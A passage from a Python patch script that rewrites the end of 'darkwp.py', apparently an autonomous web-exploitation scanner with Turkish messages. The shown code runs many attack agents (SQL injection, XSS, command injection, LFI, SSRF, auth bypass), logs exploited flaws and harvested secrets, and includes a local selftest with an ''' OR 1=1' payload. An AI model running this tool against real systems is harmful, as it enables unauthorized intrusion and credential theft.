            fh.write("\n## Ekran Goruntuleri\n\n")
            for sh in bus.data["shots"]: fh.write(f"![shot]({sh})\n")
        if bus.errors:
            fh.write("\n## Ajan Hata Logu\n\n")
            for w,e in bus.errors: fh.write(f"- [{w}] {e}\n")
    with open(jf,"w",encoding="utf-8") as fh:
        json.dump({"target":bus.target,"date":str(datetime.datetime.now()),"risk":risk,"requests":bus.req_count,"what_i_did":did,
                   "tech":bus.data["tech"],"waf":bus.data["waf"],"open_ports":bus.data["open_ports"],"subdomains":sorted(bus.data["subdomains"]),
                   "secret_keys":list(bus.data["secrets"].keys()),"authenticated":bus.data["authenticated"],"stats":bus.data["stats"],
                   "qtable":bus.data["qtable"],"summary":cnt,"new_count":len(newf),"errors":bus.errors,"findings":bus.findings},fh,ensure_ascii=False,indent=2)
    e=html.escape; cmap={"Critical":"#c00","High":"#e55","Medium":"#e90","Low":"#39f","Info":"#888"}
    shots="".join(f"<img src='{e(sh)}' style='max-width:100%;border:1px solid #333;margin:8px'>" for sh in bus.data["shots"])
    rows="".join(f"<tr><td>{i}</td><td>{e(f['name'])}</td><td style='color:{cmap.get(f['severity'],'#000')};font-weight:bold'>{e(f['severity'])}</td>"
        f"<td>{'✔' if f['exploited'] else '–'}</td><td style='font:11px monospace'>{e(f['url'])}</td>"
        f"<td style='font:11px monospace'>{e(f['how'] or '')}</td></tr>" for i,f in enumerate(ordered,1))
    with open(hf,"w",encoding="utf-8") as fh:
        fh.write("<!DOCTYPE html><html><head><meta charset='utf-8'><title>Pentest "+e(bus.target)+"</title>"
        "<style>body{font-family:sans-serif;margin:24px;background:#111;color:#eee}h1{color:#0ff}table{border-collapse:collapse;width:100%}"
        "td,th{border:1px solid #333;padding:6px}th{background:#222}.k{color:#0f0}</style></head><body>"
        f"<h1>Pentest Raporu v20.0</h1><p>Hedef: <b>{e(bus.target)}</b> | {datetime.datetime.now()}</p>"
        f"<p>Risk: <b class='k'>{risk}/100</b> | WAF: {e(bus.data['waf'] or '-')} | Exploited: {len(exp)} | Yeni: {len(newf)} | Istek: {bus.req_count}</p>"
        f"<h2>NE YAPTIM</h2><ul>{''.join('<li>'+e(d)+'</li>' for d in did)}</ul>"
        +(f"<h2>AI Triyaj</h2><p>{e(triage)}</p>" if triage else "")+shots+
        f"<table><tr><th>#</th><th>Bulgu</th><th>Seviye</th><th>Exp</th><th>URL</th><th>Nasil</th></tr>{rows}</table></body></html>")
    sarif(bus,sf)
    if bus.webhook: notify(bus,risk,len(exp),cnt,len(newf))
    bus.log(f"\n{C.G}=== OZET: {bus.target} ==={C.W}")
    bus.log(f"  Bulgu:{len(bus.findings)} | Exploited:{len(exp)} | Yeni:{len(newf)} | Risk:{risk}/100 | Istek:{bus.req_count}")
    for t in exp_sorted[:3]:
        bus.log(f"  {C.R}>>{C.W} [{t['severity']}] {t['name']} -> {t['url'][:70]}")
    bus.log(f"  {C.G}Raporlar: {md} | {hf} | {jf} | {sf}{C.W}")
    return len(newf)

def load_plugins(sup,bus):
    for path in glob.glob("agents/*.py"):
        try:
            spec=importlib.util.spec_from_file_location("plugin_"+os.path.basename(path)[:-3],path)
            mod=importlib.util.module_from_spec(spec); spec.loader.exec_module(mod)
            for name in dir(mod):
                obj=getattr(mod,name)
                if isinstance(obj,type) and issubclass(obj,Agent) and obj is not Agent: sup.register(obj()); bus.log(f"  [plugin] {name}")
        except Exception as e: bus.log_error("plugin:"+path,e)

def _state_dict(bus):
    return {"links":list(bus.links),"points":bus.points,"login_forms":bus.login_forms,
            "findings":bus.findings,"candidates":bus.candidates,
            "coverage":{"agents":list(bus.data["coverage"]["agents"]),"techniques":list(bus.data["coverage"]["techniques"])},
            "data":{"secrets":bus.data["secrets"],"creds":bus.data["creds"],"authenticated":bus.data["authenticated"],
                    "lfi_hits":bus.data["lfi_hits"],"oob_pending":bus.data["oob_pending"],"shots":bus.data["shots"],
                    "subdomains":list(bus.data["subdomains"]),"open_ports":bus.data["open_ports"],
                    "tech":bus.data["tech"],"waf":bus.data["waf"],"soft404_len":bus.data["soft404_len"],
                    "qtable":bus.data.get("qtable",{}),"stats":bus.data.get("stats",{})}}

def do_scan(a,oob,db,target,qtable,browser=None):
    target=(target if re.match(r"^https?://",target) else "http://"+target).rstrip("/")
    ts=datetime.datetime.now().strftime("%Y%m%d_%H%M%S"); logpath="darkwp_log_%s.log"%ts
    hdrs={}
    for h in (a.header or []):
        if ":" in h: k,v=h.split(":",1); hdrs[k.strip()]=v.strip()
    cfg={"target":target,"threads":a.threads,"timeout":a.timeout,"max_pages":a.max_pages,"depth":a.depth,"max_points":a.max_points,
         "logpath":logpath,"max_requests":a.max_requests,"jitter":a.jitter,"proxy":a.proxy,"webhook":a.webhook,"oob":oob,
         "headers":hdrs,"qtable":qtable,"exclude":getattr(a,"exclude",None),"epss":getattr(a,"epss",False),"max_seconds":getattr(a,"max_seconds",0)}
    bus=Bus(cfg); load_stats(bus,"darkwp_bandit.json"); bus.old_keys=db.known(target)
    if getattr(a,"resume",False):
        try: st=db.load_state(target)
        except Exception as e: bus.log_error("load_state",e); st=None
        if st:
            bus.load_resume(st); bus.log("  [resume] onceki durum yuklendi")
            if getattr(a,"rediscover",False): bus.data["coverage"]["agents"]=set(); bus.log("  [resume] rediscover zorlandi")
    http=Http(bus,a.timeout); bus.oracle=Oracle(http)
    owned_browser=False
    if a.browser:
        if browser is not None: bus.browser=browser
        else: bus.browser=BrowserEngine(); owned_browser=True
        if bus.browser.kind: bus.log(f"  [browser] {bus.browser.kind}")
        else: bus.log("  [browser] UYARI: Playwright/Selenium yok -> DOM XSS/screenshot/flow ATLANACAK")
    print(f"{C.BOLD}Hedef:{C.W} {target}\nLog: {logpath}")
    sup=Supervisor(bus,http)
    skip=[s.strip().lower() for s in (getattr(a,"skip",None) or "").split(",") if s.strip()]
    all_agents=[ReconAgent(),CrawlAgent(),BrowserCrawlerAgent(),FlowAgent(),JSAnalyzerAgent(),OpenAPIAgent(),ToolAgent(),
                SubdomainAgent(),TemplateAgent(),SQLiAgent(),CMdiAgent(),LFIAgent(),SSRFAgent(),RedirectAgent(),XSSAgent(),
                DOMXSSAgent(),StoredXSSAgent(),SSTIAgent(),XXEAgent(),NoSQLAgent(),IDORAgent(),JWTAgent(),AuthBypassAgent(),
                TakeoverAgent(),CRLFAgent(),CachePoisonAgent(),FileAgent(),WPAgent(),GraphQLAgent(),MassAssignmentAgent(),
                PrototypeAgent(),PlannerAgent(),AuthAgent(),FallbackAgent(),OOBFollowupAgent(),ChainAgent()]
    for tok in skip:
        if not any(tok in ag.name.lower() for ag in all_agents): bus.log(f"  [!] --skip '{tok}' hicbir ajana uymadi")
    for ag in all_agents:
        if skip and any(s in ag.name.lower() for s in skip): continue
        sup.register(ag)
    load_plugins(sup,bus)
    newc=0
    try:
        for phase in ("discover","exploit_all","followups","deep_escalation"):
            try: getattr(sup,phase)()
            except Exception as e: bus.log_error(phase,e)
    finally:
        try: db.save_state(target,_state_dict(bus))
        except Exception as e: bus.log_error("save_state",e)
        save_stats(bus,"darkwp_bandit.json")
        try: save_qtable(bus.data.get("qtable",{}),"darkwp_qtable.json")
        except Exception: pass
        try: newc=report(bus,db)
        except Exception as e: bus.log_error("report",e); newc=0
        if owned_browser and bus.browser: bus.browser.close()
    return newc

def selftest():
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    class H(BaseHTTPRequestHandler):
        def do_POST(self): self.do_GET()
        def do_GET(self):
            p=urllib.parse.unquote(self.path)
            if p.startswith("/sqli"):
                self._s(200,"You have an error in your SQL syntax near ''" if "'" in p else "id=1 ok")
            elif p.startswith("/xss"):
                q=p.split("q=")[-1] if "q=" in p else ""
                self._s(200,"<html><body>Hello "+q+"</body></html>")
            elif p=="/.env":
                self._s(200,"DB_USER=root\nDB_PASS=toor\nAPP_KEY=secret123\n")
            else:
                self._s(200,"<html><body><a href='/sqli?id=1'>s</a><a href='/xss?q=hi'>x</a></body></html>")
        def _s(self,code,body):
            b=body.encode(); self.send_response(code); self.send_header("Content-Type","text/html"); self.send_header("Content-Length",str(len(b))); self.end_headers(); self.wfile.write(b)
        def log_message(self,*a): pass
    srv=ThreadingHTTPServer(("127.0.0.1",0),H); port=srv.server_address[1]
    threading.Thread(target=srv.serve_forever,daemon=True).start()
    target=f"http://127.0.0.1:{port}"
    cfg={"target":target,"threads":4,"timeout":5,"max_pages":10,"depth":1,"max_points":20,"logpath":"selftest.log","max_requests":500,
         "jitter":0,"proxy":None,"webhook":None,"oob":None,"headers":{},"qtable":{},"exclude":None,"epss":False,"max_seconds":0}
    bus=Bus(cfg); http=Http(bus,5); bus.oracle=Oracle(http)
    bus.add_point(target+"/sqli","GET",{"id":"1"}); bus.add_point(target+"/xss","GET",{"q":"hi"})
    SQLiAgent().discover(bus,http); XSSAgent().discover(bus,http); FileAgent().discover(bus,http)
    r1=any(c["type"]=="sqli" for c in bus.candidates); print(("PASS" if r1 else "FAIL")+" [1/5] SQLi error-based tespiti")
    r2=any(c["type"]=="xss" for c in bus.candidates); print(("PASS" if r2 else "FAIL")+" [2/5] Reflected XSS tespiti")
    envc=next((c for c in bus.candidates if c.get("path")=="/.env"),None); print(("PASS" if envc else "FAIL")+" [3/5] .env kesfi (soft-404)")
    r4=bool(envc and FileAgent().exploit(envc,bus,http) and bus.data["secrets"].get("DB_PASS")=="toor"); print(("PASS" if r4 else "FAIL")+" [4/5] .env parse")
    r5=is_sql_error("You have an error in your SQL syntax") and cvss_estimate("High",True,"kesin")>=7.0 and len(tamper_variants("' OR 1=1"))>=1; print(("PASS" if r5 else "FAIL")+" [5/5] yardimcilar")
    try: srv.shutdown(); srv.server_close()
    except Exception: pass
    ok=sum([r1,r2,bool(envc),r4,r5]); print(f"\nSELFTEST: {ok}/5 PASS"); return ok==5

def main():
    global AUTOINSTALL
    ap=argparse.ArgumentParser(description="darkwp v20.0")
    ap.add_argument("-u","--url",default=None); ap.add_argument("-l","--list",default=None)
    ap.add_argument("--workers",type=int,default=3); ap.add_argument("--threads",type=int,default=20)
    ap.add_argument("--timeout",type=int,default=10); ap.add_argument("--max-pages",type=int,default=40)
    ap.add_argument("--depth",type=int,default=2); ap.add_argument("--max-points",type=int,default=70)
    ap.add_argument("--max-requests",type=int,default=8000); ap.add_argument("--jitter",type=float,default=0.0)
    ap.add_argument("--proxy",default=None); ap.add_argument("--oob",default=None); ap.add_argument("--webhook",default=None)
    ap.add_argument("--header",action="append"); ap.add_argument("--exclude",default=None); ap.add_argument("--skip",default=None)
    ap.add_argument("--browser",action="store_true"); ap.add_argument("--watch",type=int,default=0)
    ap.add_argument("--resume",action="store_true"); ap.add_argument("--rediscover",action="store_true"); ap.add_argument("--selftest",action="store_true")
    ap.add_argument("--interactsh",action="store_true"); ap.add_argument("--epss",action="store_true")
    ap.add_argument("--max-seconds",type=int,default=0)
    ap.add_argument("--autoinstall",action="store_true"); ap.add_argument("--no-autoinstall",action="store_true")
    a=ap.parse_args()
    if a.autoinstall: AUTOINSTALL=True
    elif a.no_autoinstall: AUTOINSTALL=False
    print(C.CY+C.BOLD+r"""
  ____             _  __        __  ____
 |  _ \  __ _ _ __| |/ /_      / / |  _ \ _ __
 | | | |/ _` | '__| ' // | /| / /  | |_) | '_ \
 | |_| | (_| | |  | . \__/ |/ /   |  __/| |_) |
 |____/ \__,_|_|  |_|\_\    /_/    |_|   | .__/
        Tam Otonom Sizma v20.0
"""+C.W)
    if a.selftest: ok=selftest(); sys.exit(0 if ok else 1)
    if not a.url and not a.list: ap.error("-u veya -l gerekli")
    if a.interactsh and not shutil.which("interactsh-client"):
        print(f"{C.Y}[!] interactsh-client yok -> local OOB (disaridan erisilemez){C.W}")
    oob=OOB(a.oob,getattr(a,"interactsh",False)); qtable=load_qtable("darkwp_qtable.json"); db=DB("darkwp.sqlite3")
    if oob.base: print(f"{C.G}OOB: {oob.base}{C.W}")
    targets=[a.url] if a.url else []
    if a.list:
        try:
            with open(a.list) as f: targets+=[l.strip() for l in f if l.strip() and not l.startswith("#")]
        except Exception as e: print("[!] hedef listesi:",e)
    if a.browser and len(targets)>1 and a.workers>1:
        print(f"{C.Y}[!] --browser + coklu hedef: workers=1 yapildi (RAM){C.W}"); a.workers=1
    try:
        if a.watch>0 and len(targets)==1:
            shared=None
            if a.browser: shared=BrowserEngine()
            try:
                while True:
                    try: n=do_scan(a,oob,db,targets[0],qtable,browser=shared)
                    except Exception as e: print("[!] tarama hatasi:",e); n=0
                    save_qtable(qtable,"darkwp_qtable.json")
                    print(f"\n{C.Y}[watch] {a.watch}s sonra... Yeni:{n}{C.W}\n"); time.sleep(a.watch)
            finally:
                if shared: shared.close()
        elif len(targets)>1:
            with ThreadPoolExecutor(max_workers=max(1,a.workers)) as ex:
                for fu in as_completed([ex.submit(do_scan,a,oob,db,t,qtable) for t in targets]):
                    try: fu.result()
                    except Exception as e: print("[!] hedef hatasi:",e)
            save_qtable(qtable,"darkwp_qtable.json")
        else:
            do_scan(a,oob,db,targets[0],qtable); save_qtable(qtable,"darkwp_qtable.json")
    finally:
        oob.stop()

if __name__=="__main__":
    try: main()
    except KeyboardInterrupt: print("\n[!] Durduruldu.")
'''
s = s[:i] + TAIL
open(p,"w",encoding="utf-8").write(s)
print("darkwp.py TAIL yenilendi. toplam satir:", s.count("\n")+1)
